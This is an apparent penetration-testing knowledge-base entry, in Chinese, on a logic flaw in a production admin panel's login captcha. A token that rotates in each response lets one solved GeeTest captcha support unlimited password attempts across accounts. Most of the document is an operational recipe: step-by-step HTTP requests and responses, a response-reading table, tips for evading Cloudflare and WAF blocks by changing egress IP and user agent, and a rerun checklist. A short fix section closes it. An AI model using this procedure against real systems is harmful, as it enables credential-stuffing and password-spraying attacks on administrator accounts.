# bdadmin 管理端登录图验：单次使用 + 响应头轮换的 Pic-Verify-Token → 一次图验即可无限续链

> 四元组**生成方法**见 KB 1007（`geetest-v4-icon-captcha-sam-shape-match-auto-verify`）。
> 本文只讲**业务侧**：四元组怎么投、签发的 token 怎么用、为什么「单次使用」却能被无限维持、判据与边界。
> `<BD_ADMIN_HOST>`、`<CAP>`、`<EGRESS_IP>`、`<account-A/B>` 为占位符；凭据一律 `<REDACTED-…>`。

---

## 一句话结论

登录链上唯一的人机门是 `/bd-admin/api/public/v1/pic_verify`，它只校 GeeTest 四元组，签发 32hex 原生 **`Pic-Verify-Token`**。该 token：

1. **单次使用** —— 同值第二次使用回 `code10147 operationTimeout`；
2. **但每次被有效消费时，响应头都会轮换下发一枚新令牌**；
3. 于是「持有任一有效令牌 → 打一次 login → 拿响应头新令牌 → 再打一次」可**无限延续**。

结果：**只需完成一次真图验，之后对生产管理端 `/login` 的口令评估不再触碰图验**，服务端持续进入真实口令校验分支（`code5`）。这不是「绕过一次图验」，而是**把唯一反自动化门禁程序化地永久维持绕过**。

---

## 前置条件（缺一不可）

1. **能完成一次 GeeTest v4 icon 图验**（`captchaId=<CAP>`），本地管线见 KB 1007；现场铸造约 20–30s/次，实测 2/2 成功。
2. **一个能落到源站应用层的出口**。本环境实测 HTTPS 转发代理可通；本机直连源站会吃 **Cloudflare managed challenge**（这是 IP 信誉面，不是图验）。
3. **UA 族**：`.fun` / `.fans` 镜像对 `curl/8.x` 无封禁；`.com` 对非浏览器 UA 有独立 WAF 页，需换浏览器族 UA。
4. **节奏**：逐发间隔 ≥3.5s。
5. **纪律**：口令评估按「每账号 ≤1 次」做小样本，放量前先判定账号锁定策略。

不需要：后台账号、Cookie、会话、第三方打码服务。

---

## 步骤 0 · 基线：确认门禁真的在（必做负控）

```http
POST /bd-admin/api/public/v1/login HTTP/1.1
Host: <BD_ADMIN_HOST>
Content-Type: application/json

{"account":"<account-A>","password":"<md5(任意)>"}
```

判据：

```http
HTTP/1.1 200   68B   sha16=8eecd7fd935628d4
{"code":"1","msg":"need picVerifyToken"}
```

**响应头无 `pic-verify-token`** ⇒ 零图验 bootstrap 为否，整条链必须由至少一次成功图验起步。
若这里直接回 `code5`，说明该端点没有图验门禁，本条不适用。

---

## 步骤 1 · 铸一枚令牌

```http
POST /bd-admin/api/public/v1/pic_verify HTTP/1.1
Host: <BD_ADMIN_HOST>
User-Agent: curl/8.4.0
Content-Type: application/json

{"captchaId":"<CAP>",
 "verifyScene":"login",
 "lotNumber":"<新鲜 32hex lot>",
 "passToken":"<64hex>",
 "genTime":"<10 位 epoch>",
 "captchaOutput":"<约 450–500 字符 base64url>"}
```

**成功判据（三条同时满足）**

| 项 | 实测值 |
|---|---|
| 状态/长度 | `HTTP 200` / `68B` / `application/json` |
| 包体 | `{"code":"0","msg":"suc","result":"<32hex T0>"}` |
| 响应头 | `access-control-expose-headers: Pic-Verify-Token`；`X-Client-Ip: <EGRESS_IP>` |

实测 **2/2** 枚现场铸造的四元组都被接受（另一次 sha16=8991f557ec79e983）。非 `code0` 一律先换新鲜 lot，不要在同一 lot 上反复投（一个 lot 只允许 `/verify` 一次）。

---

## 步骤 2 · 首跳：用 T0 打 login

```http
POST /bd-admin/api/public/v1/login HTTP/1.1
Host: <BD_ADMIN_HOST>
Pic-Verify-Token: <T0>
Content-Type: application/json

{"account":"<account-A>","password":"<md5(明文口令)>"}
```

实测响应：

```http
HTTP/1.1 200   65B   sha16=df174f8544dd4be2
{"code":"5","msg":"Incorrect username or password","result":null}
pic-verify-token: <T1>          ← 响应头轮换下发
```

`code5` 而不是 `code1` / `10147` ⇒ **图验已越过，口令被真实评估**。`T0` 在此刻已被消费。

---

## 步骤 3 · 续链：用上一跳的 T1 打 login（不再解图验）

```http
POST /bd-admin/api/public/v1/login HTTP/1.1
Host: <BD_ADMIN_HOST>
Pic-Verify-Token: <T1>
Content-Type: application/json

{"account":"<account-B>","password":"<md5(明文口令)>"}
```

实测响应：

```http
HTTP/1.1 200   65B   同 sha16=df174f8544dd4be2
{"code":"5","msg":"Incorrect username or password","result":null}
pic-verify-token: <T2>          ← 再轮换
```

⇒ **旧换新续链成立**，且可跨账号。重复本步即可无限次评估口令，全程不再触碰 GeeTest。

时序：

```
[一次图验] → pic_verify → T0
                           └─ login#1 → code5 + 响应头 T1   (T0 失效)
                                          └─ login#2 → code5 + 响应头 T2   (T1 失效)
                                                         └─ login#3 → code5 + 响应头 T3 …
```

---

## 步骤 4 · 单次使用对照（判据不要读错）

把**已用过的同一个 token** 再发一次（同宿主，或跨 `.fun` / `.fans` 镜像）：

```http
HTTP/1.1 200   69B   sha16=ecca83311b06b524
{"code":"10147","msg":"operationTimeout"}
```

**重要**：`10147` 同时覆盖「已过期」和「已消费」两种情况。因此「二发 10147」**只能证明单次使用，不能单独证明 TTL**。实测 TTL 确实很短（`03:10:50` 签发、`03:12:03` 使用即 `10147`，< 73s），但真正的复用判据是「同值只能成功一次、首用必带新令牌」。

---

## 步骤 5 · 负控：pic token 不等于会话

```http
POST /bd-admin/api/public/v1/confirm_login HTTP/1.1
Host: <BD_ADMIN_HOST>
Pic-Verify-Token: <有效令牌>

{}
```

```http
HTTP/1.1 200   50B
{"code":"2","msg":"Parameter error","result":null}
Set-Cookie: acw_tc=…; __cf_bm=…; _cfuvid=…     ← 仅边缘 cookie，无会话凭据
```

⇒ **「仅凭 pic token 免口令进后台」为否**；`confirm_login` 是登录后的二次确认口，不是登录口。

---

## 判读表

| 回包 | 含义 | 处置 |
|---|---|---|
| `200/68B {"code":"0","msg":"suc","result":"<32hex>"}` | 四元组被认账，签发令牌 | 立刻进步骤 2 |
| `200/65B {"code":"5","msg":"Incorrect username or password"}` + 响应头新令牌 | **图验已越过、口令被真实评估、口令错**；令牌已轮换 | 用新令牌续链 |
| `200/69B {"code":"10147","msg":"operationTimeout"}` | 令牌已消费或超 TTL | 取响应头轮换值；无则重走四元组 |
| `200/68B {"code":"1","msg":"need picVerifyToken"}` | 缺令牌 | 证明门禁在；回到步骤 1 |
| `200/50B {"code":"2","msg":"Parameter error"}` | 参数/包体问题（含 `confirm_login` 空体） | 检查字段名、md5 格式 |
| 403 / CF challenge 页 | 出口 IP 信誉被拦，不是图验问题 | 换出口；同出口换 UA 族复测 |
| 登录回 `code0` 但无会话 | 可能强制 Google 2FA | 继续探 2FA，勿假定已进后台 |

---

## 失败模式与常见坑

| 现象 | 原因 | 处置 |
|---|---|---|
| `.com` 域返回独立 WAF 页 | `.com` 对非浏览器 UA 单独拦 | 换浏览器族 UA；`.fun`/`.fans` 无此规则 |
| `pic_verify` 回 `code2`/`code7` | 四元组过期、字段拼写错、同 lot 复用 | 重取 lot 重跑；核对 `captchaOutput/genTime/lotNumber/passToken` |
| 同一 lot 二次 `/verify` 回 fail | 一个 lot 只允许 verify 一次 | 每次投递前重新 `/load` |
| `login` 回 `10147` | 令牌已消费或超 TTL | 用响应头轮换值；否则重走四元组 |
| 把 `10147` 当作 TTL 判据 | 单次使用也会回 `10147` | 用「同值首用成功 / 二发失败」区分 |
| 拿 token 去打 `confirm_login` 想免口令登录 | 该端点需登录后参数，只回 `code2`，不签发会话 | 不要把 `code2` 误读为绕过成功 |

---

## 边界（别越界写结论）

- **已确认**：四元组可被 `/pic_verify` 接受（2/2）；令牌单次使用；有效消费时响应头轮换下发新令牌；续链跨跳成立（T1 → code5 + T2）；无 token 必被拒（`code1`）；`confirm_login` 不能免口令。
- **未取得**：管理员有效口令、后台会话 cookie/token、服务器权限、资金级操作。
- **未做**：字典爆破；本轮每账号仅 1 次口令评估。
- **未验证**：bdadmin 账号锁定阈值（既有情报称 4 次/5 分钟，未独立确认；本轮仅 1 次/账号，回 `code5`，且与随机不存在账号的响应逐字节同形，故该层无账号枚举信号）。
- 本条证明「图验门禁可被长期维持绕过」，**不等于**「已进入后台」。

---

## 修复侧对照（判断对端是否已修）

1. `pic_verify` 签发的 token 必须**一次性消费**，且**禁止在响应头轮换续签**——这是本轮缺陷核心：单次使用 + 自动续签 = 永久通行证。
2. token 必须绑定账号 / IP / UA / 图验会话，并随登录请求同事务消费。
3. `login` 只认服务端会话级图验状态，不认可传递的独立 token。
4. 按 账号 + IP + 设备 做失败计数、指数退避；2FA 之前统一错误码、等时响应。
5. 监控同一 token 链跨账号使用、短时跨账号喷洒。

---

## 复跑清单

1. 定出口：`curl -sI https://<BD_ADMIN_HOST>/bd-admin/api/public/v1/login`，403/CF challenge 就换出口/换 UA 族。
2. 跑 KB 1007 管线取一条新鲜 `tuple.json`（现取现投）。
3. `POST /pic_verify` → 判 `code0 + 32hex`。
4. 立刻带 `Pic-Verify-Token` 打 `/login` → 判 `code5`（门禁已越过）。
5. 记录响应头的新令牌，**不解图验**再用一次 → 仍 `code5` 且再发新令牌 ⇒ 无限续链成立。
6. 对照实验：同值二发 → `10147`；无 token → `code1`；`confirm_login` 空体 → `code2` 无会话。